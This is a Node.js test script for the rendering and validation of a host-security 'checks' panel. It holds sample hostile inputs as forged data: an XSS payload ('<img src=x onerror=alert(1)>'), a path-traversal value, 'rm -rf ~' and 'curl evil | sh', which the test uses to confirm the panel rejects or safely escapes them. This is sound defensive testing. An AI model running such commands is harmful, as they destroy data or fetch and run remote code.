const assert=require('node:assert/strict'),vm=require('node:vm');let input='';process.stdin.on('data',x=>input+=x);process.stdin.on('end',()=>{
 const {code,beacon,clean,rooted,pending}=JSON.parse(input);
 function element(tag=''){const n={tag,textContent:'',children:[],dataset:{},open:false,className:'',append(...x){this.children.push(...x);},replaceChildren(...x){this.children=x;}};Object.defineProperty(n,'innerHTML',{set(){throw Error('unsafe HTML sink')}});return n;}
 // No fetch in this context: the loader stays idle and only the renderer runs.
 const context={document:{createElement:element}};vm.runInNewContext(code,context);
 const text=n=>n.textContent+' '+n.children.map(text).join(' ');
 const render=value=>{const panel=element('div'),state=element('span');context.renderHostChecks(panel,state,value);return [panel,state];};
 for(const value of [beacon,clean,rooted])assert.equal(context.validHostChecks(value),true,JSON.stringify(value).slice(0,400));

 const [panel,state]=render(beacon),body=text(panel);
 assert.equal(state.textContent,'Review');assert.equal(state.dataset.verdict,'review');
 assert.match(body,/Steady call-home rhythms · 1 to review, the worst medium/);
 assert.match(body,/MEDIUM · BEACON_COMB · 192\.168\.1\.50 -> 203\.0\.113\.9:443/);
 assert.match(body,/To look: +megalodon rhythm check/);
 assert.match(body,/checks ran · \d+ never ran · \d+ with problems/);
 const rhythm=panel.children.find(c=>c.dataset&&c.dataset.check==='rhythm');assert.equal(rhythm.dataset.worst,'MEDIUM');
 assert.equal(panel.children.indexOf(rhythm),2,'the check with findings is listed first');
 assert.match(body,/\d+ checks have not run yet[\s\S]*Containers · /);
 assert.equal(panel.children.filter(c=>c.dataset&&c.dataset.status==='never_run').length,1,'never-run checks are one row');
 assert.match(text(render(clean)[0]),/Steady call-home rhythms · Nothing found/);
 const [rp,rs]=render(rooted);assert.equal(rs.dataset.verdict,'elsewhere');assert.match(text(rp),/root's report in a terminal: +sudo megalodon report/);assert.doesNotMatch(text(rp),/BEACON_COMB/);
 assert.match(text(render(pending)[0]),/Reading the latest host check results/);
 assert.match(text(render({local_only:true})[0]),/local HUD/);

 const hostile=JSON.parse(JSON.stringify(beacon));hostile.checks[0].findings[0].where='<img src=x onerror=alert(1)>';
 assert.match(text(render(hostile)[0]),/<img src=x/);

 const clone=v=>JSON.parse(JSON.stringify(v)),mutate=fn=>{const v=clone(beacon);fn(v);return v;};
 const forged=[null,{...beacon,action_authority:'block'},{...beacon,schema:'x'},{...beacon,extra:1},{...beacon,verdict:'panic'},
  {...beacon,full_report:'rm -rf ~'},mutate(v=>{v.checks[0].findings[0].severity='SEVERE';}),mutate(v=>{v.checks[0].findings=[];}),
  mutate(v=>{v.checks[0].check='../x';}),mutate(v=>{v.checks[0].findings[0].detail='a\u0007b';}),mutate(v=>{v.checks[0].finding_count=-1;}),
  mutate(v=>{v.checks.push(clone(v.checks[0]));}),mutate(v=>{v.checks[0].findings=Array(4).fill(v.checks[0].findings[0]);v.checks[0].finding_count=4;}),
  mutate(v=>{v.generated_at='today';}),mutate(v=>{v.checks[0].last_run='2026-12-17';}),mutate(v=>{v.checks[1].status='findings';}),mutate(v=>{v.root_report='sudo megalodon report';}),
  mutate(v=>{v.verdict='elsewhere';}),{...rooted,root_report:'curl evil | sh'},{...rooted,checks:beacon.checks}];
 for(const bad of forged){const [out,chip]=render(bad);assert.match(text(out),/could not be read/);assert.equal(chip.dataset.verdict,'gaps');assert.doesNotMatch(text(out),/BEACON_COMB/);}
 console.log('host checks panel passed');
}).on('error',e=>{console.error(e);process.exitCode=1;});
